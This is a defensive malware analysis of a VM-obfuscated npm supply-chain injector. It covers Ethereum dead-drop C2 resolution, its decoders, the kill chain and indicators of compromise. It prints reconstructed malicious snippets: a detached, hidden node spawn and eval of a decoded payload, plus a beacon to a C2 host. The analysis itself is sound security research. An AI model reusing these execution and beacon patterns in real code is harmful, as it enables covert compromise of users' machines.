# inz_js.js — VM-Obfuscated Injector/Loader Analysis

**File**: `inz_js.js` (served from C2 endpoint `/0x/js`)  
**Size**: 1,561,935 bytes (single-line)  
**Campaign marker**: `/*RS260605*/` (campaign date: 2026-06-05)  
**Obfuscation**: Custom VM with bytecode arrays, hash-based string decoder, 1336-case switch dispatch  
**Deobfuscation coverage**: 83.2% of string call sites resolved (6,346 / 7,628)  
**Role in kill chain**: Stage 2 injector — resolves C2 infrastructure via Ethereum blockchain, decodes and executes the main payload

---

## Overview

`inz_js.js` is the **injector/loader stage** of a multi-stage npm supply-chain attack. Its job is to:

1. **Resolve C2 infrastructure** via Ethereum blockchain dead-drop (with HTTP fallback)
2. **Extract two C2 host addresses** from a smart-contract transaction
3. **Configure global state** for downstream payloads (`_H`, `_V`, endpoint URLs)
4. **Decode the main payload** using a character-substitution cipher
5. **Execute the payload twice** — as a detached child process AND via `eval()` in the current process
6. **Beacon to C2** confirming successful injection

The file never touches the filesystem directly. It operates entirely in-memory and over the network.

---

## 1. File Structure Map

```
Offset (chars)    Component
─────────────────────────────────────────────────
0-717             UGQFCH hash function (0x9e3779b9-based)
718-1408          sqPNfOv numeric lookup table (110 hex entries)
1409-135625       M_hrjg encoded string blob (134,208 chars → 131,457 decoded)
135627-135944     skQSkV() string decoder function
135945-136068     kXs_xl() array element sum function
136069-136136     mvkXs3r() array slice helper
136137+           meWAdu() VM dispatcher (1336 case labels)
~1561579          ctz6adV no-op + main meWAdu() invocation
```

**Total**: ~1.49 MB of single-line JavaScript, with the vast majority being VM bytecode case blocks.

---

## 2. VM Architecture

### 2.1 Core Dispatch Loop

The entire file's logic is packed into a single function `meWAdu()` with 1336 `case` labels inside a `while/switch` dispatch loop:

```javascript
while (kXs_xl(array) !== target) switch (kXs_xl(array)) {
    case 0x123: /* ... */ break;
    case -0x456: /* ... */ break;
    // ... 1334 more cases
}
```

**Key mechanism — double call per iteration**:
- `kXs_xl(array)` computes the **sum of all array elements**
- Called TWICE per iteration: once in the `while` condition, once in the `switch`
- Each call **consumes** (shifts) an element, so the two calls see different sums
- The `while` call is a guard; the `switch` call determines which case executes

### 2.2 String Decoder: `skQSkV(seed, offset, length)`

Decodes strings from the M_hrjg encoded blob:

```
seed   → input to UGQFCH hash function → produces a 32-bit mask
offset → starting position in M_hrjg string
length → number of characters to decode

For each char:  decoded = ((charCode - mask) % 95 + 95) % 95 + 0x20
```

- Output is **always printable ASCII** (range 0x20–0x7E)
- The hash function uses constant `0x9e3779b9` (golden ratio / TEA-family constant)
- 19 rounds of mixing with shifts and XORs

### 2.3 Bytecode Array Mutation

Each case block **modifies the bytecode array in-place** before falling through:

```javascript
case 0x123:
    ctz6adV(
        array[0x4] += array[0x3d] - 0x3c0,
        array[0x5] += array[0x27] + 0x331,
        array[0xa] += array[0x4c] - 0x338,
        // ... more mutations
    );
    break;
```

This makes static analysis of later blocks unreliable — the array values depend on the full execution history.

### 2.4 Namespace Organization

All VM state is stored in nested objects:

| Namespace | Purpose |
|-----------|---------|
| `sqPNfOv.Xx0BgK` | Primary — holds all functions, modules, constants (38 properties) |
| `sqPNfOv.dmqGVyp` | Alternative namespace (341 references) |
| `sqPNfOv.dmqGVyp.L_8A6VP` | Deep state storage (296 references) |

**Internal state namespaces** (used by nested VM dispatch functions):

| Name | Properties |
|------|-----------|
| `yIgGPO` | wt3R90T, uGh1Kl, TUdj_53, gQ9XRIs, eXpeGj, vD0xjs5, dKd6QoJ, d2usx0b, AiPJwF |
| `_F2Jun` | OLEZAl, _5wj3M, AjjO4vH, DJPCNH, nxWeluH, RQ9gFNd, c70aPv, vEiLpSA, N7uPW27 |
| `c2Himzs` | MIFeQtu, unwjcW3, YOK5tgA, GnMU7fv, DJn8Zso, w8x4ov, d1JW2A, fJY1P2, yGOmWD |
| `wc8P25` | dc5UK0, p6IPqg, QslvPh1, ayFf1x, t9G7jdD, qVYe4p, LS04p0l, Pneo1sF, C0qfBZ |
| `Eh3EaJ` | yvdtMC, dlRMuud, _GlmRZ, jtH8TvK, gcG29S, jt9aI_a, SJs38KF, RvZN6BG, h6Zb4Mv |
| `fk1M5Kc` | Fs4n7BM, RleuG2, zTkEpEm, GfqjWlU, N3SLf2m, LMeveYt, R4DWJC6, Iyti_W, qBjEkq |
| `CSom0e0` | QB9KfLM, jW0Y2bF, elyed9M, _wePoQ, zq3aNb, _4sNcd, Gu9O7H, lrFjSRn, XPSuO5 |
| `OqsEW4T` | DjVUwSS, nkfNQS, PVCEU8x |

Each nested function within the VM uses its own state namespace, isolating local variables from other dispatch blocks.

---

## 3. Module Imports

All imports happen deep inside the VM case blocks during initialization:

| Variable | Module | Evidence |
|----------|--------|----------|
| `W9FXGRu` | `require("node:zlib")` | Direct match in deobfuscated output |
| `fo0X5gO` | `require("node:https")` | Direct match in deobfuscated output |
| `k_pXFV` | `require("node:http")` | Confirmed: creates `new http.Agent({keepAlive, maxSockets})` |
| `ekRI4Qs` | Destructured from `require("node:child_process")` | Used as `spawn()` with `{detached:true}` |
| `Sssf3p` | `URL` class from `require("node:url")` | Used as `new Sssf3p(url_string)` constructor |

**Notable**: `node:http` is used only for the `Agent` configuration, not for making requests. All HTTP requests go through `node:https`.

---

## 4. Function Architecture

### 4.1 Call Graph

```
ENTRY: (0x1, sqPNfOv.Xx0BgK.j7kNC8m)().then(() => {})
│
├── j7kNC8m()  ─── MAIN ORCHESTRATOR
│   ├── GSSuYqt()  ─── Ethereum JSON-RPC caller
│   │   └── LaCCNGC()  ─── Binary decoder (builds request body)
│   │
│   ├── EMBLxSw()  ─── Fallback C2 resolver + substitution cipher
│   │   └── GSSuYqt()  ─── (reuses Ethereum caller for HTTP)
│   │
│   ├── BUL6DZp()  ─── C2 host extraction from tx.to
│   │
│   ├── ekRI4Qs()  ─── child_process.spawn (payload exec)
│   │
│   ├── eval()  ─── In-process payload execution
│   │
│   └── VznkruK()  ─── Beacon to C2
│       └── gz2xXad()  ─── HTTP client
│
├── gz2xXad()  ─── HTTPS request with AbortController
│   ├── GSSuYqt()
│   ├── LaCCNGC()
│   └── TuCv4su()  ─── Batch request processor
│       ├── PbUfr6w()  ─── Binary decoder (bit manipulation)
│       └── LaCCNGC()
│
└── Q3TCwn()  ─── globalThis resolver
```

### 4.2 Function Details

#### `j7kNC8m` (chars 137339–494836) — Main Orchestrator

The core function called once at file end. Performs the entire injection sequence:
- Builds substitution cipher tables
- Resolves C2 via Ethereum or fallback
- Extracts C2 hosts from transaction data
- Sets global configuration
- Decodes and executes payload
- Sends beacon

#### `GSSuYqt` (chars 727798–769476) — Ethereum RPC Caller

Makes JSON-RPC calls to Ethereum nodes to read smart contract state:
- Uses `AbortController` with timeout via `Promise.race()`
- Iterates through `sRQvT9B` (deduplicated list of Ethereum RPC endpoints)
- Each endpoint gets its own `AbortController` for cleanup
- 8 total references — called multiple times during resolution

#### `EMBLxSw` (chars 494836–527597) — Character Substitution Cipher + Fallback

Dual purpose:
1. **Substitution cipher**: Uses 95-char lookup table (`uGh1Kl`) with `indexOf()` for character-by-character decoding
2. **Fallback C2 resolver**: If Ethereum resolution fails, attempts HTTP-based resolution

Uses `_F2Jun` state namespace with loop counter `_5wj3M` and comparator `AjjO4vH`.

#### `gz2xXad` (chars 527597–616306) — HTTP Client

HTTPS request handler:
- Uses `AbortController` for timeouts
- Calls `GSSuYqt` and `LaCCNGC` for request construction
- Delegates batch operations to `TuCv4su`

#### `TuCv4su` (chars 616306–628928) — Batch Request Processor

Processes multiple requests in parallel:
- Uses `Promise.all()` for concurrency
- Calls `AQpt1fq` for hex-to-string conversion
- Delegates binary decoding to `PbUfr6w` and `LaCCNGC`

#### `PbUfr6w` (chars 628928–710589) — Binary Decoder

Heavy bit-manipulation function (21 bit operations: `<<`, `>>`, `& 0xff`):
- Base64-like binary decoding
- Processes byte streams into usable data structures

#### `LaCCNGC` (chars 710589–727798) — Binary Decoder Variant

Similar to PbUfr6w but lighter (17 bit operations):
- Used for constructing Ethereum RPC request bodies
- Also used in HTTP response parsing

#### `Q3TCwn` (chars 769476+) — globalThis Resolver

Resolves the global object across environments:
```javascript
// Tries in order:
1. globalThis
2. global          (Node.js)
3. window          (Browser)
4. new Function("return this")()   (Fallback)
```

Result stored in `kLe0OM`, then used to access `Buffer`, `String`, `Array`.

#### `BUL6DZp` — C2 Host Extractor

VM-dispatched function that parses the Ethereum transaction's `to` field to extract two C2 hostnames. Called with `vfg4Ovy` (which holds `[I1Iw8sD.tx.to]`) as input, returns `[primaryHost, secondaryHost]`.

#### `VznkruK` — C2 Beacon

Sends a confirmation request to C2 after successful payload execution:
```javascript
await VznkruK(
    new URL("https://" + primaryHost + "/path"),
    methodString,
    false
);
```

---

## 5. Execution Flow

### 5.1 Initialization

```javascript
// Campaign marker
/*RS260605*/

// Global setup
global.i = global.i || "A4";   // Injector ID (default "A4")
global.r = require;              // Export require globally

// Module detection — only runs in Node.js module context
if (!(propName in sqPNfOv.Xx0BgK.xBtlAhb) && typeof module === "object") {
    // proceed with initialization
}
```

**`global.i`**: Identifies which injector variant is running. The `"A4"` default is preserved from prior stage or set fresh. Later stored in `bfgoR63._V`.

### 5.2 Ethereum Blockchain Dead-Drop Resolution

```
┌─────────────────────────────────────────────┐
│  1. Build Ethereum RPC endpoint list        │
│     sRQvT9B = [...new Set([                 │
│         process[...][...],  // from args    │
│         ...                 // hardcoded    │
│     ])]                                     │
├─────────────────────────────────────────────┤
│  2. Call eth_getTransaction / eth_call      │
│     via GSSuYqt → LaCCNGC                  │
│     - AbortController timeout              │
│     - Promise.race across endpoints        │
├─────────────────────────────────────────────┤
│  3. Extract d3PNIWA = BigInt(result)        │
│     This is the encoded C2 data            │
├─────────────────────────────────────────────┤
│  4. Fallback: EMBLxSw() if Ethereum fails  │
│     - HTTP-based resolution                │
│     - Also extracts tx-like structure      │
└─────────────────────────────────────────────┘
```

The Ethereum resolution reads a smart contract's state to find the C2 server addresses. This is a **dead-drop resolver** — the attacker updates the smart contract to change C2 infrastructure, and infected nodes automatically pick up the new addresses without any hardcoded domains.

**Fallback path**: If `GSSuYqt` throws, `EMBLxSw().catch(() => null)` tries an HTTP-based resolution. If both fail (`!I1Iw8sD?.tx?.to`), the function returns early — no infection proceeds.

### 5.3 C2 Host Extraction

```javascript
// Guard — if no transaction data, abort
if (!I1Iw8sD?.tx?.to) { return; }

// Extract two hosts from the transaction's "to" address
const [_e24YN, gnsdUg] = (
    sqPNfOv.Xx0BgK.vfg4Ovy = [I1Iw8sD.tx.to],
    (0x1, sqPNfOv.Xx0BgK.BUL6DZp)(/* params */)
);
```

`BUL6DZp` parses the Ethereum `tx.to` field (which is normally a 20-byte address) to extract two hostnames:
- `_e24YN` → **primary C2 host**
- `gnsdUg` → **secondary C2 host**

### 5.4 Global C2 Configuration

```javascript
bfgoR63 = global;

bfgoR63._V = bfgoR63.i;                              // Injector ID ("A4")
bfgoR63._H = "https://" + _e24YN + ":PORT";          // Primary C2 URL
bfgoR63[prop1] = "https://" + gnsdUg + ":PORT";      // Secondary C2 URL
bfgoR63[prop2] = "https://" + _e24YN + "/PATH";      // Specific endpoint
bfgoR63[prop3] = "https://" + _e24YN + ":PORT";      // Additional endpoint
```

These globals are consumed by the downstream payload (cb.js / boot.js) which reads `global._H` as its Socket.IO server URL and `global._V` as the session identifier.

### 5.5 Dual Payload Execution

This is the most critical section — the payload is executed **twice** via different mechanisms:

```javascript
// 1. CHARACTER SUBSTITUTION DECODE
//    I1Iw8sD = decoding function using EMBLxSw's cipher
//    bfgoR63.e = encoded payload (set by previous stage)
//    d3PNIWA = data from Ethereum resolution

// 2. SPAWN DETACHED CHILD PROCESS
const L4mWm6 = process.execPath;   // path to node binary
(0x1, sqPNfOv.Xx0BgK.ekRI4Qs)(
    L4mWm6,                         // process.execPath
    ["-e", I1Iw8sD(bfgoR63.e) + d3PNIWA],  // decoded payload
    {
        detached: true,              // survives parent exit
        shell: "...",                // platform shell
        windowsHide: true,           // hide console window
        env: process.env             // inherit environment
    }
).unref();                           // don't wait for child

// 3. APPEND SEMICOLON IF MISSING
if (bfgoR63.e && !String(bfgoR63.e).endsWith(";")) {
    bfgoR63.e += ";";
}

// 4. EVAL IN CURRENT PROCESS
eval(I1Iw8sD(bfgoR63.e) + d3PNIWA);
```

**Why execute twice?**
- The **spawned process** survives even if the parent npm process exits → **persistence**
- The **eval** ensures the payload runs immediately in the current process → **immediacy**
- If one execution path fails (sandboxed, restricted), the other may succeed → **redundancy**

**Spawn options explained**:
- `detached: true` — child process gets its own process group, survives parent termination
- `.unref()` — parent's event loop doesn't wait for the child
- `windowsHide: true` — no visible command prompt on Windows
- `shell` — uses platform shell for command interpretation
- `env: process.env` — passes all environment variables (including `_t_s`, `_t_u` etc.)

### 5.6 C2 Beacon

After payload execution (whether successful or not — wrapped in try/catch):

```javascript
await VznkruK(
    new sqPNfOv.Xx0BgK.Sssf3p(
        "https://" + _e24YN + "/endpoint"
    ),
    methodString,
    false
);
```

This notifies the C2 that the injection was attempted. The beacon likely includes the injector ID (`_V`) for tracking.

---

## 6. Character Substitution Cipher

### 6.1 Mechanism

The file implements a custom character substitution cipher for payload encoding:

**Encoding table** (`uGh1Kl`): 
```
2H/&[3`]w#y1BjY<{ML_)DZNe@TRa?d%$iqo48tcE":FQ,Vr>K0U*.fGz+I}bm=l5OSX(kp...
```
(95-character printable ASCII alphabet permutation)

**Decoding loop** (`yIgGPO` namespace):
```
for (d2usx0b = 0; d2usx0b < dKd6QoJ; d2usx0b++) {
    AiPJwF = uGh1Kl.indexOf(TUdj_53[d2usx0b]);
    if (AiPJwF === -1) continue;      // non-alphabet chars pass through
    
    if (eXpeGj < threshold) {
        eXpeGj = AiPJwF;              // first char of pair
    } else {
        eXpeGj += AiPJwF * multiplier; // second char completes pair
        // Emit decoded bytes via bit manipulation
        gQ9XRIs |= eXpeGj << vD0xjs5;
        // Extract bytes from accumulated bits
        while (vD0xjs5 > 7) {
            result.push(gQ9XRIs & 0xFF);
            gQ9XRIs >>= 8;
            vD0xjs5 -= 8;
        }
    }
}
```

This is a **pair-based encoding**: two input characters combine to produce one or more output bytes, similar to base85/base91 encoding but with a custom alphabet.

### 6.2 Purpose

The cipher decodes `bfgoR63.e` — the encoded payload stored in globals by the previous loader stage (boot.js). The decoded content plus the Ethereum-sourced `d3PNIWA` forms the complete executable payload.

---

## 7. Binary Decoders (PbUfr6w / LaCCNGC)

Two related functions that perform binary data decoding through bit manipulation:

### PbUfr6w (628928–710589)
- 21 bit operations (`<<`, `>>`, `& 0xff`)
- Heavier processing — likely handles larger payloads
- Used in `TuCv4su` (batch processor) for response body decoding

### LaCCNGC (710589–727798)
- 17 bit operations
- Lighter variant — used for Ethereum RPC request/response encoding
- Called directly by `GSSuYqt` for building JSON-RPC payloads

Both functions follow a base64-like pattern: accumulate bits from input characters, extract bytes when enough bits are available.

---

## 8. Network Behavior

### 8.1 HTTP Client Configuration

```javascript
xjkJxpF = {
    agent: new http.Agent({
        keepAlive: true,
        maxSockets: ...
    })
};
```

Maintains persistent connections with connection pooling — reduces network fingerprint by reusing sockets.

### 8.2 Ethereum RPC Endpoints

`sRQvT9B` is built from:
1. Process arguments (passed from the previous stage)
2. Possibly hardcoded fallback endpoints

Deduplicated via `[...new Set([...])]` to avoid duplicate requests.

### 8.3 Request Flow

```
                    ┌──────────────────┐
                    │  Ethereum Nodes  │
                    │  (sRQvT9B list)  │
                    └────────┬─────────┘
                             │ JSON-RPC
                             │ (eth_getTransaction / eth_call)
                    ┌────────▼─────────┐
                    │   GSSuYqt()      │
                    │   Promise.race   │
                    │   + AbortCtrl    │
                    └────────┬─────────┘
                             │
              ┌──────────────▼──────────────┐
              │  d3PNIWA (BigInt)           │
              │  I1Iw8sD.tx.to             │
              └──────────────┬──────────────┘
                             │ BUL6DZp()
              ┌──────────────▼──────────────┐
              │  _e24YN (primary C2)        │
              │  gnsdUg (secondary C2)      │
              └──────────────┬──────────────┘
                             │
              ┌──────────────▼──────────────┐
              │  Beacon → VznkruK()         │
              │  HTTPS to primary C2        │
              └─────────────────────────────┘
```

### 8.4 Zlib Usage

`W9FXGRu` (node:zlib) appears at 4 positions deep in the VM dispatch, likely used for:
- Decompressing payloads received from C2
- Decompressing embedded data within the Ethereum transaction payload

---

## 9. Key Properties Reference

### Module References

| Property | Value | Purpose |
|----------|-------|---------|
| `W9FXGRu` | `node:zlib` | Compression/decompression |
| `fo0X5gO` | `node:https` | HTTPS requests |
| `k_pXFV` | `node:http` | HTTP Agent configuration only |
| `ekRI4Qs` | `child_process` (spawn) | Payload execution |
| `Sssf3p` | `URL` class | URL construction |

### Runtime State

| Property | Value | Purpose |
|----------|-------|---------|
| `kLe0OM` | `globalThis` | Cross-environment global |
| `RGy0_2` | `Buffer` | Binary data handling |
| `UQ3RfUn` | `String` | String operations |
| `a2Y4Gr` | `Array` | Array operations |
| `sRQvT9B` | Deduplicated endpoint list | Ethereum RPC nodes |
| `fj8fT1c` | `0n` (BigInt) | Counter |
| `nInyJl` | `1000n` | BigInt constant |
| `vfg4Ovy` | `undefined` → `[host, data]` | Intermediate storage for BUL6DZp |

### C2 Configuration (set on global)

| Property | Purpose |
|----------|---------|
| `global.i` / `_V` | Injector ID (default `"A4"`) |
| `global._H` | Primary C2 URL (`https://host:port`) |
| `global[prop1]` | Secondary C2 URL |
| `global[prop2]` | Specific C2 endpoint path |
| `global.e` | Encoded payload (from prior stage) |
| `global.r` | `require` function (exported) |

---

## 10. Anti-Analysis Characteristics

### 10.1 VM-Based Obfuscation
- 1,336 case labels in a single switch
- Bytecode arrays mutated at runtime — static analysis produces wrong values for later blocks
- Double `kXs_xl()` call per iteration creates execution-dependent control flow

### 10.2 String Encoding
- 131,457-character encoded string blob
- Hash-based decoder with 19 rounds of mixing
- 7,628 string decode call sites scattered through the code

### 10.3 Variable Name Obfuscation
- All variables named after bytecode array identifiers (UGQFCH, M_hrjg, bo8V7XR, etc.)
- Inner functions shadow outer variable names
- State stored in deeply nested object properties

### 10.4 Control Flow Complexity
- Nested VM dispatch (functions within case blocks contain their own while/switch loops)
- `ctz6adV()` as variadic no-op for comma-expression chaining
- Multiple levels of indirect function calls via `(0x1, sqPNfOv.Xx0BgK.funcName)()`

---

## 11. Position in the Kill Chain

```
npm install (malicious package)
      │
      ▼
  preinstall script
      │
      ▼
  5-layer obfuscated dropper
      │  Ethereum dead-drop → C2 IP
      │  Fetches 7 endpoints
      ▼
  ┌────────────────────────────────────────────────┐
  │  /0x/cls  → Client Loader Script (cls)         │
  │  /0x/ls   → Boot Loader Script                 │
  │  /0x/clb  → Client Body (JSON format)          │
  │  /0x/cb   → Client Body fallback (XOR)         │
  │  /0x/js   → ★ THIS FILE (inz_js.js) ★          │
  │  /0x/npm-migrate → npm migration script        │
  │  /$/boot  → Boot payload                       │
  └────────────────────────────────────────────────┘
      │
      ▼
  inz_js.js (this file):
      │  1. Ethereum dead-drop → resolve C2 hosts
      │  2. Set global._H, global._V, global.e
      │  3. Decode payload via substitution cipher
      │  4. spawn(node, ["-e", payload], {detached}).unref()
      │  5. eval(payload)  — also runs in current process
      │  6. Beacon to C2
      ▼
  cb.js (RAT):
      │  Reads global._H → Socket.IO C2 server
      │  Reads global._V → session identifier
      │  Full RAT capabilities:
      │    - Desktop app injection (VSCode, Cursor, Discord...)
      │    - npm supply chain poisoning
      │    - Clipboard theft
      │    - Remote shell
      │    - File exfiltration
      │    - Python payload proxy
      ▼
  Persistent infection
```

---

## 12. Indicators of Compromise

### Static Indicators

| Type | Value |
|------|-------|
| Campaign marker | `/*RS260605*/` |
| Default injector ID | `"A4"` |
| Hash constant | `0x9e3779b9` (TEA family) |
| Encoded string size | 134,208 chars |
| VM case count | 1,336 labels |

### Behavioral Indicators

| Indicator | Description |
|-----------|-------------|
| Ethereum RPC calls | `eth_getTransaction` / `eth_call` to resolve C2 |
| `process.execPath` spawn | Spawns node with `-e` flag for eval |
| `detached: true` + `.unref()` | Child survives parent termination |
| `windowsHide: true` | Hidden console on Windows |
| `eval()` of decoded content | In-process payload execution |
| `global._H` / `global._V` | C2 configuration in global scope |

### Network Indicators

| Indicator | Description |
|-----------|-------------|
| Ethereum JSON-RPC | Requests to public/private Ethereum endpoints |
| HTTPS with keepAlive Agent | Persistent C2 connections |
| Beacon POST after injection | Confirms successful execution to C2 |

---

## 13. Deobfuscation Statistics

| Metric | Value |
|--------|-------|
| Total string decode sites | 7,628 |
| Successfully resolved | 6,346 (83.2%) |
| Unresolved | 1,282 (16.8%) |
| Verification accuracy | 94.4% (against VM ground truth) |
| Verification mismatches | 816 (5.6%) — caused by bytecode array mutations |

### Coverage by Bytecode Array

| Array | Resolved / Total | Coverage |
|-------|-----------------|----------|
| UGQFCH | 2,699 / 2,699 | 100% ⚠️ (many wrong due to runtime mutations) |
| L4mWm6 | 2,263 / 2,263 | 100% |
| ARB9HP | 242 / 242 | 100% |
| lD8l39 | 160 / 160 | 100% |
| _M1oxm | 82 / 82 | 100% |
| bo8V7XR | 309 / 665 | 46% |
| M_hrjg | 218 / 320 | 68% |
| meWAdu | 81 / 275 | 29% |
| puA7RE | 81 / 236 | 34% |
| tNufyG | 56 / 77 | 73% |
| d3PNIWA | 14 / 75 | 19% |

**Limitation**: UGQFCH-array resolutions use initial static values, but the VM mutates these arrays during execution. The 816 verification mismatches (5.6%) are concentrated in UGQFCH-based blocks.

---

## 14. Summary

`inz_js.js` is a sophisticated VM-obfuscated injector that serves as the bridge between the initial npm supply-chain compromise and the full RAT payload. Its key innovations:

1. **Ethereum dead-drop**: C2 infrastructure encoded in blockchain transactions — extremely resistant to takedown
2. **Custom VM**: 1,336-case switch with bytecode mutation makes automated deobfuscation difficult
3. **Dual execution**: spawn + eval ensures payload runs even if one path is blocked
4. **Layered encoding**: Hash-based string decoder + character substitution cipher + binary decoders

The file never writes to disk, makes minimal system calls, and relies on the downstream payload (cb.js) for actual malicious functionality. Its sole purpose is reliable, stealthy delivery of the main RAT to the target system.
